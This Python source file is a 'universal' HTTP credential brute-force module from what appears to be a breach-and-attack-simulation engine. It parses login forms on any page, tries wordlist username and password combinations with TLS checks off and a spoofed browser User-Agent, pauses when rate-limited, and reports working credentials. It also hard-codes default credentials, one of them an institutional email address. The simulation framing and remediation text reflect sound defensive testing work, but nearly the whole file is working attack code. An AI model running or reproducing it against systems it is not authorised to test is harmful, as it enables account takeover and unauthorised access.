"""
Universal HTTP Credential Bruteforce Module
Works on any login page - auto-detects form fields and success
"""

import re
import logging
import requests
import urllib3
from urllib.parse import urljoin, urlparse
from typing import List
from bs4 import BeautifulSoup

from bas_engine.attack_modules.base import BaseAttackModule
from bas_engine.models.simulation import Severity

urllib3.disable_warnings()
logger = logging.getLogger("secureforge.module.http_bruteforce")

DEFAULT_USERNAMES = ["admin", "user35@tlsoc.cse.iitb.ac.in"]
DEFAULT_PASSWORDS = ["admin", "password", "123456", "user35"]

USERNAME_FIELDS = ["username", "user", "email", "login", "uname", "usr", "mail", "_user", "identifier", "log"]
PASSWORD_FIELDS = ["password", "pass", "passwd", "pwd", "secret", "_pass", "passw"]


class HTTPBruteForceModule(BaseAttackModule):

    MODULE_NAME  = "http_bruteforce"
    DESCRIPTION  = "Universal HTTP credential bruteforce — works on any login page"
    MITRE_TACTIC = "Credential Access"
    MITRE_IDS    = ["T1110", "T1110.001"]

    def _load_lines(self, path, default):
        try:
            with open(path) as f:
                lines = [l.strip() for l in f if l.strip()]
            return lines if lines else default
        except Exception:
            return default

    def _parse_form(self, html, base_url):
        soup = BeautifulSoup(html, "html.parser")

        login_form = None
        for form in soup.find_all("form"):
            if form.find("input", {"type": "password"}):
                login_form = form
                break

        if not login_form:
            return base_url, {}, None, None

        action = login_form.get("action", "")
        action_url = urljoin(base_url, action) if action else base_url

        hidden_fields = {}
        for inp in login_form.find_all("input", {"type": "hidden"}):
            name = inp.get("name")
            value = inp.get("value", "")
            if name:
                hidden_fields[name] = value

        user_field = None
        for inp in login_form.find_all("input"):
            inp_type = inp.get("type", "text").lower()
            inp_name = inp.get("name", "").lower()
            inp_id = inp.get("id", "").lower()
            if inp_type in ("text", "email", "tel"):
                for f in USERNAME_FIELDS:
                    if f in inp_name or f in inp_id:
                        user_field = inp.get("name")
                        break
                if not user_field:
                    user_field = inp.get("name")
            if user_field:
                break

        pass_field = None
        for inp in login_form.find_all("input", {"type": "password"}):
            pass_field = inp.get("name")
            break

        return action_url, hidden_fields, user_field, pass_field

    def _has_login_form(self, html):
        """Check if the page still has a password input — means we're still on login page."""
        soup = BeautifulSoup(html, "html.parser")
        return bool(soup.find("input", {"type": "password"}))

    def _detect_success(self, before_url, after_url, after_html):
        """
        Strict success detection:
        1. No password field in response (not on login page anymore)
        2. URL changed
        Both must be true for success.
        """
        url_changed = urlparse(before_url).path != urlparse(after_url).path
        still_on_login = self._has_login_form(after_html)

        return url_changed and not still_on_login

    def _try_one(self, login_url, username, password, timeout):
        try:
            s = requests.Session()
            s.verify = False
            s.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"})

            r = s.get(login_url, timeout=timeout, allow_redirects=True)
            before_url = r.url

            action_url, hidden_fields, user_field, pass_field = self._parse_form(r.text, before_url)

            if not user_field or not pass_field:
                return "other", action_url, user_field, pass_field

            payload = dict(hidden_fields)
            payload[user_field] = username
            payload[pass_field] = password

            r2 = s.post(action_url, data=payload, timeout=timeout, allow_redirects=True)

            if r2.status_code == 429:
                return "rate_limited", action_url, user_field, pass_field

            if self._detect_success(before_url, r2.url, r2.text):
                return "success", action_url, user_field, pass_field

            return "auth_failed", action_url, user_field, pass_field

        except requests.exceptions.Timeout:
            return "timeout", None, None, None
        except requests.exceptions.ConnectionError:
            return "refused", None, None, None
        except Exception as e:
            logger.error(f"Auth error: {e}")
            return "other", None, None, None

    async def execute(self) -> List:

        findings  = []
        successes = []
        total     = 0

        target = self.target
        if not target.startswith("http"):
            target = "https://" + target

        timeout = float(self.options.get("timeout", 10.0))

        usernames = self._load_lines(
            self.options.get("username_file", "bas_engine/attack_modules/wordlists/usernames.txt"),
            DEFAULT_USERNAMES
        )
        passwords = self._load_lines(
            self.options.get("password_file", "bas_engine/attack_modules/wordlists/passwords.txt"),
            DEFAULT_PASSWORDS
        )

        print(f"\n[HTTP_BRUTEFORCE] Target: {target}")
        print(f"[HTTP_BRUTEFORCE] {len(usernames)} usernames x {len(passwords)} passwords = {len(usernames)*len(passwords)} combos\n")

        try:
            s = requests.Session()
            s.verify = False
            r = s.get(target, timeout=timeout)
            action_url, _, user_field, pass_field = self._parse_form(r.text, r.url)
            print(f"[FORM DETECTED] action='{action_url}' user_field='{user_field}' pass_field='{pass_field}'\n")
        except Exception:
            print("[FORM] Could not pre-detect form\n")

        for password in passwords:
            for username in usernames:
                total += 1
                result, action, uf, pf = self._try_one(target, username, password, timeout)

                if result == "success":
                    print(f"[SUCCESS] {username}:{password}  ✓")
                    successes.append((username, password))
                elif result == "auth_failed":
                    print(f"[FAIL]    {username}:{password}")
                elif result == "timeout":
                    print(f"[TIMEOUT] {username}:{password}")
                elif result == "rate_limited":
                    import time
                    print(f"[RATELIMIT] {username}:{password} — waiting 5s")
                    time.sleep(5)
                elif result == "refused":
                    print(f"[REFUSED] {username}:{password} — cannot reach target")
                else:
                    print(f"[OTHER]   {username}:{password}")

        print(f"\n[DONE] {total} attempts | {len(successes)} success(es)")

        if successes:
            findings.append(self.finding(
                title="HTTP Credential Compromise",
                description=f"{len(successes)} valid credential pair(s) found: {successes}",
                severity=Severity.CRITICAL,
                mitre_id="T1110.001",
                evidence=str(successes),
                remediation="Enable MFA, implement account lockout, deploy WAF rate limiting.",
            ))
        else:
            findings.append(self.finding(
                title="HTTP Credential Attack — No Success",
                description=f"{total} credential attempts, none succeeded.",
                severity=Severity.INFO,
            ))

        findings.append(self.finding(
            title="Bruteforce Telemetry",
            description="Universal HTTP credential attack telemetry",
            severity=Severity.INFO,
            raw_data={
                "total_attempts": total,
                "successes": successes,
                "target": target,
            },
        ))

        return findings
